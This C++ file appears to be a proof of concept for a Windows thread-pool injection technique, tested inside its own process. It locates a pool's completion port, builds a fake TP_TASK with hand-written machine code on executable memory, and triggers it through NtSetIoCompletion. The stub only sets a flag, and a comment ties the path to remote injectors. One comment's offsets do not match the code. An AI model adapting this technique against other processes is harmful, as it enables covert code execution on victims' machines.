// Proves the fabricated-TP_TASK path inside this process: take a real TP_WAIT,
// find the thread pool's completion port among the handles it references, post a
// task whose Callbacks table points at local code, and confirm the pool worker
// calls it. Same call path a remote injector would use.
#include <cstdio>
#include <cstring>
#include <string>
#include <windows.h>

using NtQo = LONG(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using NtSetIo = LONG(NTAPI*)(HANDLE, PVOID, PVOID, LONG, ULONG_PTR);
using NtQiw = LONG(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);

struct ObjTypeInfo {
    struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } TypeName;
    ULONG rest[28];
};

static volatile LONG g_fired = 0;

static void CALLBACK DummyWait(PTP_CALLBACK_INSTANCE, PVOID, PTP_WAIT, TP_WAIT_RESULT) {}

int main(int argc, char** argv) {
    const bool haltAfterCallback = argc > 1 && argv[1][0] == 'h';
    setvbuf(stdout, nullptr, _IONBF, 0);
    PTP_WAIT wait = CreateThreadpoolWait(DummyWait, nullptr, nullptr);
    if (!wait) { printf("CreateThreadpoolWait failed %lu\n", GetLastError()); return 2; }
    printf("TP_WAIT at %p\n", (void*)wait);

    auto ntQo = (NtQo)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQueryObject");

    // The wait object holds a pointer to the pool; the pool holds the completion
    // port handle. Walk one level and identify the handle by object type rather
    // than trusting a struct offset.
    unsigned char block[0x400]{};
    {
        // Stay inside the committed region: the pool object allocation is smaller
        // than the window we want to scan.
        MEMORY_BASIC_INFORMATION mbi{};
        SIZE_T room = sizeof(block);
        if (VirtualQuery((LPCVOID)wait, &mbi, sizeof(mbi)) == sizeof(mbi)) {
            uintptr_t start = (uintptr_t)wait;
            uintptr_t end = (uintptr_t)mbi.BaseAddress + mbi.RegionSize;
            if (end > start && end - start < room) room = end - start;
        }
        memcpy(block, (const void*)wait, room);
    }

    auto isIoCompletion = [&](uintptr_t value) -> bool {
        if (value == 0 || value > 0x10000) return false;
        unsigned char typeBuffer[0x400]{};
        ULONG returned = 0;
        if (ntQo((HANDLE)value, 2, typeBuffer, sizeof(typeBuffer), &returned) < 0) return false;
        auto* ti = (ObjTypeInfo*)typeBuffer;
        std::wstring name(ti->TypeName.Buffer, ti->TypeName.Length / sizeof(wchar_t));
        return name == L"IoCompletion";
    };

    HANDLE port = nullptr;
    for (size_t i = 0; i + 8 <= sizeof(block) && !port; i += 8) {
        uintptr_t value = 0;
        memcpy(&value, block + i, sizeof(value));
        if (value < 0x10000 || value > 0x00007FFFFFFFFFFF) continue;

        unsigned char nested[0x100]{};
        SIZE_T got = 0;
        if (!ReadProcessMemory(GetCurrentProcess(), (LPCVOID)value, nested, sizeof(nested), &got) || got < 8)
            continue;
        for (size_t k = 0; k + 8 <= sizeof(nested); k += 8) {
            uintptr_t field = 0;
            memcpy(&field, nested + k, sizeof(field));
            if (isIoCompletion(field)) {
                printf("  wait+0x%zX -> pool 0x%llX, pool+0x%zX -> IoCompletion handle 0x%llX\n",
                       i, (unsigned long long)value, k, (unsigned long long)field);
                port = (HANDLE)field;
                break;
            }
        }
    }
    if (!port) { printf("pool completion port not found\n"); return 3; }

    // Dump the pool and its own factory handle so the field order is known
    // rather than inferred.
    {
        auto qiw = (NtQiw)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQueryInformationWorkerFactory");
        (void)qiw;
        uintptr_t poolAddress = 0;
        for (size_t i = 0; i + 8 <= sizeof(block); i += 8) {
            uintptr_t value = 0;
            memcpy(&value, block + i, sizeof(value));
            if (value < 0x10000 || value > 0x00007FFFFFFFFFFF) continue;
            unsigned char nested[0x100]{};
            SIZE_T got = 0;
            if (!ReadProcessMemory(GetCurrentProcess(), (LPCVOID)value, nested, sizeof(nested), &got)) continue;
            for (size_t k = 0; k + 8 <= sizeof(nested); k += 8) {
                uintptr_t field = 0;
                memcpy(&field, nested + k, sizeof(field));
                if (isIoCompletion(field)) { poolAddress = value; break; }
            }
            if (poolAddress) break;
        }
        unsigned char poolBytes[0x90]{};
        SIZE_T got = 0;
        if (poolAddress && ReadProcessMemory(GetCurrentProcess(), (LPCVOID)poolAddress,
                                             poolBytes, sizeof(poolBytes), &got)) {
            printf("pool dump at 0x%llX:\n", (unsigned long long)poolAddress);
            for (size_t k = 0; k + 8 <= got; k += 8) {
                uintptr_t q = 0;
                memcpy(&q, poolBytes + k, sizeof(q));
                printf("  +0x%02zX = 0x%llX\n", k, (unsigned long long)q);
            }
        }
    }

    // Fabricated task page: TP_TASK | callbacks table | stub | flag mirror.
    unsigned char* page = (unsigned char*)VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE,
                                                       PAGE_EXECUTE_READWRITE);
    if (!page) { printf("alloc failed %lu\n", GetLastError()); return 4; }
    memset(page, 0, 0x1000);

    uintptr_t stubAddress = (uintptr_t)(page + 0x80);
    uintptr_t tableAddress = (uintptr_t)(page + 0x60);

    // ntdll!TppWorkerThread reads the callback from KeyContext+0x38
    // (TP_DIRECT.Callback) and calls it with (Instance, KeyContext, ApcContext,
    // IoStatusBlock). TP_DIRECT is Task(0x20) + Lock(0x20) +
    // IoCompletionInformationList(0x28) + Callback(0x38).
    unsigned char* s = page + 0x80;
    size_t n = 0;
    s[n++] = 0x48; s[n++] = 0xB8;                 // mov rax, &g_fired
    uintptr_t target = (uintptr_t)&g_fired;
    for (int b = 0; b < 8; ++b) s[n++] = (unsigned char)((target >> (8 * b)) & 0xFF);
    s[n++] = 0xC7; s[n++] = 0x00; s[n++] = 0x01; s[n++] = 0x00; s[n++] = 0x00; s[n++] = 0x00;
    if (haltAfterCallback) { s[n++] = 0xEB; s[n++] = 0xFE; }   // jmp $
    else { s[n++] = 0xC3; }                                    // ret

    memcpy(page + 0x60, &stubAddress, 8);
    memcpy(page + 0x68, &stubAddress, 8);
    memcpy(page + 0x00, &tableAddress, 8);        // TP_TASK.Callbacks
    memcpy(page + 0x38, &stubAddress, 8);         // TP_DIRECT.Callback

    // The worker unlinks the task after the callback; a zeroed LIST_ENTRY makes
    // that a write through a null pointer. Self-referential entries make it a
    // no-op. 0x10 is TP_TASK.ListEntry, 0x30 is TP_DIRECT.IoCompletionInformationList.
    uintptr_t basePage = (uintptr_t)page;
    for (uintptr_t offset : { (uintptr_t)0x10, (uintptr_t)0x28 }) {
        uintptr_t link = basePage + offset;
        memcpy(page + offset, &link, 8);
        memcpy(page + offset + 8, &link, 8);
    }

    auto ntSetIo = (NtSetIo)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtSetIoCompletion");
    LONG status = ntSetIo(port, page, nullptr, 0, 0);
    printf("NtSetIoCompletion status=0x%08lX\n", (unsigned long)status);

    for (int i = 0; i < 20 && g_fired == 0; ++i) Sleep(50);
    printf("fired=%ld\n", (long)g_fired);

    CloseThreadpoolWait(wait);
    return g_fired ? 0 : 1;
}



